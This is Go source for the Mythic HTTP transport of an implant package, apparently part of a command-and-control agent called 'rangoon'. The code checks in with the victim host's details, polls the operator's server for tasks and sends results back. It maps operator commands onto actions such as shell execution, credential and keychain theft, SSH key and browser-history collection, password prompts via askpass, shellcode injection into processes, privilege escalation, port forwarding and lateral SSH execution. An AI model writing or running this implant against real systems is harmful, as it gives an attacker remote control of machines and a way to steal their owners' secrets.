package implant

import (
	"bytes"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	neturl "net/url"
	"os"
	"runtime"
	"strconv"
	"strings"
	"time"

	"rangoon/internal/config"
	"rangoon/internal/mythiccrypto"
	"rangoon/internal/protocol"
)

type mythicCheckinRequest struct {
	Action       string   `json:"action"`
	UUID         string   `json:"uuid"`
	IPs          []string `json:"ips,omitempty"`
	OS           string   `json:"os,omitempty"`
	User         string   `json:"user,omitempty"`
	Host         string   `json:"host,omitempty"`
	PID          int      `json:"pid,omitempty"`
	Architecture string   `json:"architecture,omitempty"`
	Domain       string   `json:"domain,omitempty"`
	Integrity    int      `json:"integrity_level,omitempty"`
	ProcessName  string   `json:"process_name,omitempty"`
}

type mythicCheckinResponse struct {
	Action string `json:"action"`
	ID     string `json:"id"`
	Status string `json:"status"`
	Error  string `json:"error,omitempty"`
}

type mythicGetTaskingRequest struct {
	Action      string           `json:"action"`
	TaskingSize int              `json:"tasking_size"`
	Responses   []mythicResponse `json:"responses,omitempty"`
}

type mythicGetTaskingResponse struct {
	Action string       `json:"action"`
	Tasks  []mythicTask `json:"tasks"`
	Status string       `json:"status,omitempty"`
	Error  string       `json:"error,omitempty"`
}

type mythicTask struct {
	ID         string `json:"id"`
	Command    string `json:"command"`
	Parameters string `json:"parameters"`
}

type mythicResponse struct {
	TaskID     string `json:"task_id"`
	UserOutput string `json:"user_output,omitempty"`
	Stdout     string `json:"stdout,omitempty"`
	Stderr     string `json:"stderr,omitempty"`
	Status     string `json:"status,omitempty"`
	Completed  bool   `json:"completed"`
}

func (a *agent) runMythicHTTP() error {
	payloadUUID := strings.TrimSpace(config.MythicPayloadUUID)
	if payloadUUID == "" {
		return fmt.Errorf("mythic-http requires config.MythicPayloadUUID; build with -payload-uuid")
	}
	key, err := mythicConfiguredKey()
	if err != nil {
		return err
	}
	a.mythicKey = key

	callbackUUID, err := a.mythicCheckin(payloadUUID)
	if err != nil {
		return fmt.Errorf("mythic checkin: %w", err)
	}
	a.sid = callbackUUID

	var pending []mythicResponse
	for {
		tasks, err := a.mythicGetTasking(callbackUUID, pending)
		if err != nil {
			time.Sleep(a.currentSleep())
			continue
		}
		pending = nil
		for _, task := range tasks {
			if task.Command == "die" || task.Command == "exit" {
				pending = append(pending, mythicResponse{
					TaskID:     task.ID,
					UserOutput: "exiting",
					Status:     "success",
					Completed:  true,
				})
				_, _ = a.mythicGetTasking(callbackUUID, pending)
				return nil
			}
			rangoonTask, err := rangoonTaskFromMythic(task)
			if err != nil {
				pending = append(pending, mythicResponse{
					TaskID:     task.ID,
					UserOutput: err.Error(),
					Status:     "error: invalid task",
					Completed:  true,
				})
				continue
			}
			pending = append(pending, mythicResponseFromRangoon(Execute(rangoonTask, a)))
		}
		a.sleepFor()
	}
}

func (a *agent) mythicCheckin(payloadUUID string) (string, error) {
	meta := collectMeta(a)
	pid, _ := strconv.Atoi(meta.PID)
	req := mythicCheckinRequest{
		Action:       "checkin",
		UUID:         payloadUUID,
		IPs:          splitMetaAddrs(meta.Addrs),
		OS:           meta.OS,
		User:         meta.Username,
		Host:         meta.Hostname,
		PID:          pid,
		Architecture: mythicArch(meta.Arch),
		Integrity:    mythicIntegrityLevel(),
		ProcessName:  os.Args[0],
	}

	var resp mythicCheckinResponse
	if err := a.mythicPost(payloadUUID, req, &resp); err != nil {
		return "", err
	}
	if resp.Status != "" && resp.Status != "success" {
		if resp.Error != "" {
			return "", fmt.Errorf("%s: %s", resp.Status, resp.Error)
		}
		return "", fmt.Errorf("status %q", resp.Status)
	}
	if resp.ID == "" {
		return "", fmt.Errorf("checkin response missing callback id")
	}
	return resp.ID, nil
}

func (a *agent) mythicGetTasking(callbackUUID string, responses []mythicResponse) ([]mythicTask, error) {
	req := mythicGetTaskingRequest{
		Action:      "get_tasking",
		TaskingSize: -1,
		Responses:   responses,
	}
	var resp mythicGetTaskingResponse
	if err := a.mythicPost(callbackUUID, req, &resp); err != nil {
		return nil, err
	}
	if resp.Status != "" && resp.Status != "success" {
		if resp.Error != "" {
			return nil, fmt.Errorf("%s: %s", resp.Status, resp.Error)
		}
		return nil, fmt.Errorf("status %q", resp.Status)
	}
	return resp.Tasks, nil
}

func (a *agent) mythicPost(outerUUID string, msg any, out any) error {
	body, err := mythicPack(outerUUID, msg, a.mythicKey)
	if err != nil {
		return err
	}
	req, err := http.NewRequest(http.MethodPost, mythicEndpoint(a.url), bytes.NewReader(body))
	if err != nil {
		return err
	}
	req.Header.Set("Content-Type", "text/plain")
	dressRequest(req)

	resp, err := a.client.Do(req)
	if err != nil {
		return err
	}
	defer resp.Body.Close()
	if resp.StatusCode < 200 || resp.StatusCode >= 300 {
		return fmt.Errorf("HTTP %d", resp.StatusCode)
	}
	respBody, err := io.ReadAll(resp.Body)
	if err != nil {
		return err
	}
	_, err = mythicUnpack(respBody, out, a.mythicKey)
	return err
}

// mythicConfiguredKey parses the build-time crypto settings. A nil key
// with a nil error means plaintext MVP mode.
func mythicConfiguredKey() ([]byte, error) {
	switch ct := strings.ToLower(strings.TrimSpace(config.MythicCryptoType)); ct {
	case "", "none":
		return nil, nil
	case "aes256_hmac":
		return mythiccrypto.ParseKey(config.MythicEncKey)
	default:
		return nil, fmt.Errorf("mythic-http: unsupported crypto type %q (want none or aes256_hmac)", config.MythicCryptoType)
	}
}

// mythicPack builds a request body for the configured crypto mode:
// plaintext MVP (no key) or Mythic aes256_hmac (UUID + sealed blob).
func mythicPack(outerUUID string, msg any, key []byte) ([]byte, error) {
	if key == nil {
		return mythicPackPlaintext(outerUUID, msg)
	}
	j, err := json.Marshal(msg)
	if err != nil {
		return nil, err
	}
	body, err := mythiccrypto.SealMessage(outerUUID, key, j)
	if err != nil {
		return nil, err
	}
	return []byte(body), nil
}

// mythicUnpack is the response side of mythicPack.
func mythicUnpack(body []byte, out any, key []byte) (string, error) {
	if key == nil {
		return mythicUnpackPlaintext(body, out)
	}
	prefix, msg, err := mythiccrypto.OpenMessage(key, string(body))
	if err != nil {
		return "", err
	}
	if err := json.Unmarshal(msg, out); err != nil {
		return "", err
	}
	return prefix, nil
}

func mythicPackPlaintext(outerUUID string, msg any) ([]byte, error) {
	outerUUID = strings.TrimSpace(outerUUID)
	if len(outerUUID) != 36 {
		return nil, fmt.Errorf("Mythic UUID must be 36 characters, got %d", len(outerUUID))
	}
	j, err := json.Marshal(msg)
	if err != nil {
		return nil, err
	}
	raw := append([]byte(outerUUID), j...)
	out := make([]byte, base64.StdEncoding.EncodedLen(len(raw)))
	base64.StdEncoding.Encode(out, raw)
	return out, nil
}

func mythicUnpackPlaintext(body []byte, out any) (string, error) {
	body = bytes.TrimSpace(body)
	raw := make([]byte, base64.StdEncoding.DecodedLen(len(body)))
	n, err := base64.StdEncoding.Decode(raw, body)
	if err != nil {
		return "", err
	}
	raw = raw[:n]
	if len(raw) < 36 {
		return "", fmt.Errorf("Mythic response shorter than UUID prefix")
	}
	outerUUID := string(raw[:36])
	if err := json.Unmarshal(raw[36:], out); err != nil {
		return "", err
	}
	return outerUUID, nil
}

func mythicEndpoint(rawURL string) string {
	parsed, err := neturl.Parse(rawURL)
	if err != nil {
		return strings.TrimRight(rawURL, "/") + "/agent_message"
	}
	if parsed.Path == "" || parsed.Path == "/" {
		parsed.Path = "/agent_message"
	}
	return parsed.String()
}

func rangoonTaskFromMythic(task mythicTask) (protocol.Task, error) {
	args, err := rangoonArgsFromMythic(task.Command, task.Parameters)
	if err != nil {
		return protocol.Task{}, err
	}
	cmd := strings.ToLower(strings.TrimSpace(task.Command))
	if alias, ok := mythicCommandAlias[cmd]; ok {
		cmd = alias
	}
	return protocol.Task{ID: task.ID, Cmd: cmd, Args: args}, nil
}

// mythicCommandAlias maps Mythic command names to different native
// Rangoon commands where the semantics differ.
var mythicCommandAlias = map[string]string{
	// Rangoon's read returns base64 for transfers; Mythic cat displays
	// file contents, so route it through the shell instead.
	"cat": "shell",
}

func rangoonArgsFromMythic(command string, rawParams string) ([]string, error) {
	rawParams = strings.TrimSpace(rawParams)
	if rawParams == "" || rawParams == "{}" {
		if command == "ls" {
			return []string{"."}, nil
		}
		return nil, nil
	}

	var params map[string]any
	if strings.HasPrefix(rawParams, "{") {
		if err := json.Unmarshal([]byte(rawParams), &params); err != nil {
			return nil, fmt.Errorf("parse %s parameters: %w", command, err)
		}
	} else {
		params = map[string]any{"raw": rawParams}
	}

	switch command {
	case "info", "sysinfo", "pwd", "ps", "exit", "env", "netstat", "interfaces",
		"routes", "disk_usage", "defenses", "creds", "rspawn", "tcc", "keychain",
		"ps_net", "privesc", "persist_list", "wifi", "browser_history", "id_rsa",
		"clipboard", "clipboard_watch":
		return nil, nil
	case "cat", "ls":
		path := stringParam(params, "path")
		if path == "" {
			path = stringParam(params, "raw")
		}
		if path == "" {
			path = "."
		}
		if command == "cat" {
			return []string{"cat", path}, nil
		}
		return []string{path}, nil
	case "cd":
		path := stringParam(params, "path")
		if path == "" {
			path = stringParam(params, "raw")
		}
		if path == "" {
			return nil, fmt.Errorf("cd requires path")
		}
		return []string{path}, nil
	case "rm":
		path := stringParam(params, "path")
		if path == "" {
			path = stringParam(params, "raw")
		}
		if path == "" {
			return nil, fmt.Errorf("rm requires path")
		}
		return []string{path}, nil
	case "find":
		path := stringParam(params, "path")
		if path == "" {
			path = "."
		}
		args := []string{path}
		if pattern := stringParam(params, "pattern"); pattern != "" {
			args = append(args, pattern)
		}
		return args, nil
	case "service_status":
		name := stringParam(params, "name")
		if name == "" {
			name = stringParam(params, "raw")
		}
		if name == "" {
			return nil, fmt.Errorf("service_status requires a service name")
		}
		return []string{name}, nil
	case "keychain_find":
		service := stringParam(params, "service")
		if service == "" {
			service = stringParam(params, "name")
		}
		if service == "" {
			service = stringParam(params, "raw")
		}
		if service == "" {
			return nil, fmt.Errorf("keychain_find requires a service name")
		}
		return []string{service}, nil
	case "spotlight":
		query := stringParam(params, "query")
		if query == "" {
			query = stringParam(params, "raw")
		}
		if query == "" {
			return nil, fmt.Errorf("spotlight requires a query")
		}
		return []string{query}, nil
	case "shell":
		line := stringParam(params, "command_line")
		if line == "" {
			line = stringParam(params, "raw")
		}
		if line == "" {
			return nil, fmt.Errorf("shell requires a command line")
		}
		return []string{line}, nil
	case "exec":
		program := stringParam(params, "program")
		if program == "" {
			return nil, fmt.Errorf("exec requires a program")
		}
		args := []string{program}
		if rest := stringParam(params, "arguments"); rest != "" {
			args = append(args, strings.Fields(rest)...)
		}
		return args, nil
	case "portscan":
		host := stringParam(params, "host")
		if host == "" {
			return nil, fmt.Errorf("portscan requires a host")
		}
		ports := stringParam(params, "ports")
		args := []string{host}
		if ports != "" {
			args = append(args, strings.FieldsFunc(ports, func(r rune) bool {
				return r == ',' || r == ' '
			})...)
		}
		return args, nil
	case "rportfwd":
		port := stringParam(params, "port")
		host := stringParam(params, "host")
		dport := stringParam(params, "dport")
		if port == "" || host == "" || dport == "" {
			return nil, fmt.Errorf("rportfwd requires port, host and dport")
		}
		return []string{port, host, dport}, nil
	case "link_tcp":
		port := stringParam(params, "port")
		if port == "" {
			return nil, fmt.Errorf("link_tcp requires a port")
		}
		return []string{port}, nil
	case "rspawnto":
		path := stringParam(params, "path")
		if path == "" {
			path = stringParam(params, "program")
		}
		if path == "" {
			return nil, fmt.Errorf("rspawnto requires an executable path")
		}
		args := []string{path}
		if rest := stringParam(params, "arguments"); rest != "" {
			args = append(args, strings.Fields(rest)...)
		}
		return args, nil
	case "rinject":
		pid := stringParam(params, "pid")
		hex := stringParam(params, "hexshell")
		if pid == "" || hex == "" {
			return nil, fmt.Errorf("rinject requires pid and hexshell (file-based shellcode is not yet supported through Mythic)")
		}
		if !strings.HasPrefix(hex, "hex:") {
			hex = "hex:" + hex
		}
		return []string{pid, hex}, nil
	case "sshexec":
		host := stringParam(params, "host")
		user := stringParam(params, "username")
		key := stringParam(params, "key_path")
		cmd := stringParam(params, "command")
		if host == "" || user == "" || key == "" || cmd == "" {
			return nil, fmt.Errorf("sshexec requires host, username, key_path and command")
		}
		return []string{host, user, key, cmd}, nil
	case "jxa", "osa":
		script := stringParam(params, "script")
		if script == "" {
			script = stringParam(params, "raw")
		}
		if script == "" {
			return nil, fmt.Errorf("%s requires a script", command)
		}
		return []string{script}, nil
	case "askpass":
		return []string{stringParam(params, "text")}, nil
	case "sleep":
		seconds := stringParam(params, "seconds")
		jitter := stringParam(params, "jitter")
		if seconds == "" {
			raw := strings.Fields(stringParam(params, "raw"))
			if len(raw) > 0 {
				seconds = raw[0]
			}
			if len(raw) > 1 {
				jitter = raw[1]
			}
		}
		if seconds == "" {
			return nil, fmt.Errorf("sleep requires seconds")
		}
		if jitter == "" {
			return []string{seconds}, nil
		}
		return []string{seconds, jitter}, nil
	default:
		return nil, fmt.Errorf("unsupported Mythic command: %s", command)
	}
}

func mythicResponseFromRangoon(result protocol.Result) mythicResponse {
	resp := mythicResponse{TaskID: result.TaskID, Completed: true}
	if result.Error != "" {
		resp.Status = "error"
		resp.UserOutput = result.Error
		resp.Stderr = result.Error
		return resp
	}
	resp.Status = "success"
	resp.UserOutput = result.Data
	resp.Stdout = result.Data
	return resp
}

func stringParam(params map[string]any, key string) string {
	v, ok := params[key]
	if !ok || v == nil {
		return ""
	}
	switch t := v.(type) {
	case string:
		return strings.TrimSpace(t)
	case float64:
		if t == float64(int64(t)) {
			return strconv.FormatInt(int64(t), 10)
		}
		return strconv.FormatFloat(t, 'f', -1, 64)
	case bool:
		return strconv.FormatBool(t)
	default:
		return strings.TrimSpace(fmt.Sprint(t))
	}
}

func splitMetaAddrs(raw string) []string {
	var out []string
	for _, part := range strings.Split(raw, ",") {
		part = metadataIPString(part)
		if part != "" {
			out = append(out, part)
		}
	}
	return out
}

func mythicArch(arch string) string {
	switch arch {
	case "amd64":
		return "x64"
	case "386":
		return "x86"
	default:
		return arch
	}
}

func mythicIntegrityLevel() int {
	if runtime.GOOS != "windows" && os.Geteuid() == 0 {
		return 4
	}
	return 2
}
